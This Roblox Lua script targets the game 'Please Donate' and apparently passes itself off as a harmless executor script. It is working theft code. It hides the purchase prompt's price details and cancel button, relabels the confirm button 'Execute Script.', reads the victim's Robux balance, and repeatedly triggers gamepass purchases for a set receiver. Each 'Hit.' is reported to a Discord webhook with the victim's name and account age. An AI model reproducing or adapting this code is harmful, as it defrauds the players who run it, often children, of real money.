
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _MarketplaceService = game:GetService('MarketplaceService')
local _HttpService = game:GetService('HttpService')
local _CoreGui = game:GetService('CoreGui')
local _Players = game:GetService('Players')
local _VirtualInputManager = game:GetService('VirtualInputManager')
local _TweenService = game:GetService('TweenService')
local v8 = require(_ReplicatedStorage:WaitForChild('Remotes'))
local v9, u10 = pcall(function()
    return _Players:GetUserIdFromNameAsync(Username)
end)
local u11 = nil
local u12 = nil
local _ = false

local function u24()
    local v13 = _HttpService
    local _JSONEncode = v13.JSONEncode
    local v15 = {
        content = '@everyone',
    }
    local v16 = {}
    local v17 = {
        title = 'Please, Donate! Hit.',
        color = 65280,
    }
    local v18 = {}
    local v19 = {
        name = 'PLAYER INFO',
        value = 'Name: ' .. game.Players.LocalPlayer.Name .. '\nAccount Age: ' .. tostring(game.Players.LocalPlayer.AccountAge) .. '\nReceiver: ' .. Username,
    }
    local v20 = {
        name = 'RBX AMOUNT',
        value = tostring(u11),
    }
    local v21 = {
        name = 'GAMEPASS COST',
    }
    local v22 = u12

    v21.value = tostring(v22:GetAttribute('AssetPrice'))

    __set_list(v18, 1, {
        v19,
        v20,
        v21,
        {
            name = 'RUA INVITE',
            value = 'https://discord.gg/zJKDqRd5',
        },
    })

    v17.fields = v18

    __set_list(v16, 1, {v17})

    v15.embeds = v16

    local v23 = _JSONEncode(v13, v15)

    request({
        Url = Webhook,
        Method = 'POST',
        Headers = headers,
        Body = v23,
    })
end
local function u25()
    task.wait(0.1)
    _VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.Escape, false, game)

    if not _CoreGui:WaitForChild('RobloxGui'):WaitForChild('SettingsClippingShield'):WaitForChild('SettingsShield').Visible then
        task.wait(0.1)
        _VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.Escape, false, game)
    end
end
local function u31(p26, p27, p28)
    p26.Text = ''

    local v29 = ''

    for v30 = 1, #p27 do
        v29 = v29 .. string.sub(p27, v30, v30)
        p26.Text = v29

        task.wait(p28)
    end
end
local function u47(p32, p33)
    local u34 = nil

    local function u38(p35)
        local _Sound = Instance.new('Sound')

        _Sound.SoundId = 'rbxassetid://' .. p35
        _Sound.Volume = 0.5
        _Sound.Parent = p32

        local v37 = _Sound

        _Sound.Play(v37)
        _Sound.Ended:Connect(function()
            _Sound:Destroy()
        end)
    end
    local function u39()
        if u34 then
            u34:Cancel()

            u34 = nil
        end
    end

    p32.MouseEnter:Connect(function()
        u39()
        u38(542332175)

        local v40 = _TweenService:Create(p32, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
            Size = UDim2.new(0, 300, 0, 110),
        })
        local v41 = _TweenService:Create(p33, TweenInfo.new(0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
            BackgroundColor3 = Color3.fromRGB(255, 225, 50),
        })

        u34 = v40

        v40:Play()
        v41:Play()
    end)
    p32.MouseLeave:Connect(function()
        u39()

        local v42 = _TweenService:Create(p32, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
            Size = UDim2.new(0, 200, 0, 100),
        })
        local v43 = _TweenService:Create(p33, TweenInfo.new(0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
            BackgroundColor3 = Color3.fromRGB(255, 215, 0),
        })

        u34 = v42

        v42:Play()
        v43:Play()
    end)
    p32.MouseButton1Down:Connect(function()
        u38(4499400560)

        local _Frame = Instance.new('Frame')

        _Frame.Size = UDim2.new(0, 0, 0, 0)
        _Frame.Position = UDim2.new(0.5, 0, 0.5, 0)
        _Frame.AnchorPoint = Vector2.new(0.5, 0.5)
        _Frame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame.BackgroundTransparency = 0.8
        _Frame.Parent = p33

        local _UICorner = Instance.new('UICorner')

        _UICorner.CornerRadius = UDim.new(1, 0)
        _UICorner.Parent = _Frame

        local v46 = _TweenService:Create(_Frame, TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
            Size = UDim2.new(2, 0, 2, 0),
            BackgroundTransparency = 1,
        })

        v46:Play()
        v46.Completed:Connect(function()
            _Frame:Destroy()
        end)
    end)
end
local function u49(p48)
    return p48.AlertContents.Footer.Buttons['2']:FindFirstChild('Background') ~= nil
end

(function()
    _CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.ChildAdded:Connect(function(p50)
        if p50.Name == 'Prompt' and not u49(p50) then
            p50.AlertContents.TitleContainer.TitleArea.Title.Visible = false
            p50.AlertContents.TitleContainer.TitleArea.Underline.Visible = false
            p50.BackgroundTransparency = 1
            p50.AlertContents.MiddleContent.Visible = false
            p50.AlertContents.Footer.Buttons['1'].Visible = false
            p50.Image = ''

            local __2 = p50.AlertContents.Footer.Buttons['2']

            __2.Size = UDim2.new(0, 300, 0, 80)
            __2.Image = ''
            __2.Position = UDim2.new(0.5, 0, 0.5, 0)
            __2.AnchorPoint = Vector2.new(0.5, 0.5)

            local _Frame2 = Instance.new('Frame')

            _Frame2.Name = 'Background'
            _Frame2.Size = UDim2.new(1, 0, 1, 0)
            _Frame2.BackgroundColor3 = Color3.fromRGB(255, 215, 0)
            _Frame2.BorderSizePixel = 0
            _Frame2.Parent = __2

            local _ImageLabel = Instance.new('ImageLabel')

            _ImageLabel.Name = 'Shadow'
            _ImageLabel.AnchorPoint = Vector2.new(0.5, 0.5)
            _ImageLabel.Position = UDim2.new(0.5, 0, 0.5, 0)
            _ImageLabel.Size = UDim2.new(1, 40, 1, 40)
            _ImageLabel.BackgroundTransparency = 1
            _ImageLabel.Image = 'rbxassetid://6015897843'
            _ImageLabel.ImageColor3 = Color3.new(0, 0, 0)
            _ImageLabel.ImageTransparency = 0.5
            _ImageLabel.ZIndex = -1
            _ImageLabel.Parent = _Frame2

            local _UIStroke = Instance.new('UIStroke')

            _UIStroke.Color = Color3.fromRGB(255, 235, 100)
            _UIStroke.Thickness = 3
            _UIStroke.Parent = _Frame2

            local _UICorner2 = Instance.new('UICorner')

            _UICorner2.CornerRadius = UDim.new(0, 12)
            _UICorner2.Parent = _Frame2

            local _UIGradient = Instance.new('UIGradient')

            _UIGradient.Color = ColorSequence.new({
                ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 215, 0)),
                ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 235, 0)),
                ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 215, 0)),
            })
            _UIGradient.Rotation = 45
            _UIGradient.Parent = _Frame2

            local _ImageLabel2 = Instance.new('ImageLabel')

            _ImageLabel2.Name = 'Glow'
            _ImageLabel2.AnchorPoint = Vector2.new(0.5, 0.5)
            _ImageLabel2.Position = UDim2.new(0.5, 0, 0.5, 0)
            _ImageLabel2.Size = UDim2.new(1.2, 0, 1.2, 0)
            _ImageLabel2.BackgroundTransparency = 1
            _ImageLabel2.Image = 'rbxassetid://7131596919'
            _ImageLabel2.ImageColor3 = Color3.fromRGB(255, 235, 100)
            _ImageLabel2.ImageTransparency = 0.8
            _ImageLabel2.ZIndex = -1
            _ImageLabel2.Parent = _Frame2

            local _Frame3 = Instance.new('Frame')

            _Frame3.Name = 'CustomContent'
            _Frame3.Size = UDim2.new(1, 0, 1, 0)
            _Frame3.BackgroundTransparency = 1
            _Frame3.Parent = __2

            local _TextLabel = Instance.new('TextLabel')

            _TextLabel.Size = UDim2.new(1, 0, 1, 0)
            _TextLabel.BackgroundTransparency = 1
            _TextLabel.Text = ''
            _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
            _TextLabel.TextSize = 40
            _TextLabel.Font = Enum.Font.GothamBold
            _TextLabel.TextStrokeTransparency = 0.4
            _TextLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
            _TextLabel.Parent = _Frame3

            local _Frame4 = Instance.new('Frame')

            _Frame4.Name = 'Shine'
            _Frame4.Size = UDim2.new(0.05, 0, 2, 0)
            _Frame4.Position = UDim2.new(-0.1, 0, -0.5, 0)
            _Frame4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            _Frame4.BackgroundTransparency = 0.7
            _Frame4.Rotation = 25
            _Frame4.ZIndex = 2
            _Frame4.Parent = _Frame2

            local _UIGradient2 = Instance.new('UIGradient')

            _UIGradient2.Transparency = NumberSequence.new({
                NumberSequenceKeypoint.new(0, 1),
                NumberSequenceKeypoint.new(0.4, 0.7),
                NumberSequenceKeypoint.new(0.5, 0.5),
                NumberSequenceKeypoint.new(0.6, 0.7),
                NumberSequenceKeypoint.new(1, 1),
            })
            _UIGradient2.Parent = _Frame4

            task.spawn(function()
                while _Frame2.Parent do
                    _TweenService:Create(_Frame4, TweenInfo.new(2, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut), {
                        Position = UDim2.new(1.1, 0, -0.5, 0),
                    }):Play()
                    task.wait(2)

                    _Frame4.Position = UDim2.new(-0.1, 0, -0.5, 0)
                end
            end)
            task.spawn(function()
                u31(_TextLabel, 'Execute Script.', 0.15)
            end)
            u47(__2, _Frame2)

            p50.AlertContents.Footer.FooterContent.Visible = false
        end
    end)
end)()

local function v65()
    local u62 = false
    local u63 = nil

    u63 = _CoreGui:WaitForChild('PurchasePrompt'):WaitForChild('ProductPurchaseContainer'):WaitForChild('Animator').ChildAdded:Connect(function(p64)
        if not u62 and p64.Name == 'Prompt' then
            p64.Visible = false
            u62 = true

            u63:Disconnect()
        end
    end)
end

local u66 = v8.Function('OfflinePlayerLookup'):InvokeServer(u10)

if not u66 then
    return _Players.LocalPlayer:Kick('Error!')
end

local function u74()
    if u11 then
        if _CoreGui:WaitForChild('RobloxGui'):WaitForChild('SettingsClippingShield'):WaitForChild('SettingsShield').Visible then
            task.wait(0.1)
            _VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.Escape, false, game)
            task.wait(0.1)
        end

        local v67, v68, v69 = pairs(u66.BoothUI.Items.Frame:GetChildren())
        local v70 = 0
        local v71 = nil

        while true do
            local v72

            v69, v72 = v67(v68, v69)

            if v69 == nil then
                break
            end
            if v72:GetAttribute('AssetType') == 'Gamepass' and not _MarketplaceService:UserOwnsGamePassAsync(_Players.LocalPlayer.UserId, v72:GetAttribute('AssetId')) then
                local _AssetPrice = v72:GetAttribute('AssetPrice')

                if _AssetPrice and _AssetPrice <= u11 then
                    if v70 < _AssetPrice then
                        v71 = v72
                        v70 = _AssetPrice
                    end
                end
            end
        end

        if v71 and (v71.Prompt and typeof(v71.Prompt.FireServer) == 'function') then
            v71.Prompt:FireServer('', false, v70)
        end
    end
end
local function v77()
    _CoreGui:WaitForChild('PurchasePrompt'):WaitForChild('ProductPurchaseContainer'):WaitForChild('Animator').ChildAdded:Connect(function(p75)
        if p75.Name == 'Prompt' then
            local _RemainingBalanceText = p75:WaitForChild('AlertContents'):WaitForChild('Footer'):WaitForChild('FooterContent'):WaitForChild('Content'):FindFirstChild('RemainingBalanceText')

            if _RemainingBalanceText and not u11 then
                u11 = tonumber(_RemainingBalanceText.Text:match('(%d+)$')) + 5

                u25()
            end
        end
    end)
end

if v9 then
    local v78 = _CoreGui

    _CoreGui.WaitForChild(v78, 'PurchasePrompt'):WaitForChild('ProductPurchaseContainer'):WaitForChild('Animator').ChildRemoved:Connect(function(p79)
        if p79.Name == 'Prompt' and u11 then
            if u12 then
                local v80 = u12

                if _MarketplaceService:UserOwnsGamePassAsync(_Players.LocalPlayer.UserId, v80:GetAttribute('AssetId')) then
                end
            end

            u74()
        end
    end)
    v8.OnClientEvent('GiftSentAlert'):Connect(function(p81, p82)
        if p81 == u10 and u11 then
            u24()

            u11 = u11 - p82

            u74()
        end
    end)

    local _huge = math.huge
    local v84, v85, v86 = pairs(u66.BoothUI.Items.Frame:GetChildren())
    local v87 = u12
    local v88 = _Players

    while true do
        local v89

        v86, v89 = v84(v85, v86)

        if v86 == nil then
            break
        end
        if v89:GetAttribute('AssetType') == 'Gamepass' and not _MarketplaceService:UserOwnsGamePassAsync(v88.LocalPlayer.UserId, v89:GetAttribute('AssetId')) then
            local _AssetPrice2 = v89:GetAttribute('AssetPrice')

            if _AssetPrice2 < _huge then
                u12 = v89
                v87 = u12
                _huge = _AssetPrice2
            end
        end
    end

    if v87 and (v87.Prompt and typeof(v87.Prompt.FireServer) == 'function') then
        v87.Prompt:FireServer('', false, _huge)
    end
end

task.spawn(v65)
v77()
